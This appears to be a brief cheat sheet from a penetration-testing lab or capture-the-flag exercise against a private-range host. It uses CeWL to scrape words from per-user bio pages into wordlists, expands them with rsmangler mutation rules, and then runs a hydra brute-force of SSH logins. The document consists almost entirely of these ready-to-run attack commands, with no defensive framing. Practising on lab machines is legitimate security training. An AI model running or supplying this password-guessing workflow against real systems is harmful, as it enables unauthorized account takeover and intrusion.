## Cewl
* `sudo cewl -d 1 http://10.0.5.21/bios/samwise | egrep '^[A-Z]' >> samwise.small.txt`
* `sudo cewl -d 1 http://10.0.5.21/bios/pippin | egrep '^[A-Z]' >> pippin.small.txt`
* `sudo cewl -d 1 http://10.0.5.21/bios/bilbo| egrep '^[A-Z]' >> bilbo.small.txt`
* `sudo cewl -d 1 http://10.0.5.21/bios/frodo | egrep '^[A-Z]' >> frodo.small.txt`

## Rsmangler
* `rsmangler --file samwise.small.txt -x 12 -m 9  -a -l -s -i -e -p -u --output samwise.mangled.txt`
* `rsmangler --file pippin.small.txt -x 12 -m 9  -a -l -s -i -e -p -u --output pippin.mangled.txt`
* `rsmangler --file bilbo.small.txt -x 12 -m 9  -a -l -s -i -e -p -u --output bilbo.mangled.txt`
* `rsmangler --file frodo.small.txt -x 12 -m 9  -a -l -s -i -e -p -u --output frodo.mangled.txt`

## Bruteforcing
* `sudo hydra -l firstname.lastname -P wordlist.txt 10.0.5.21 -t 4 ssh`


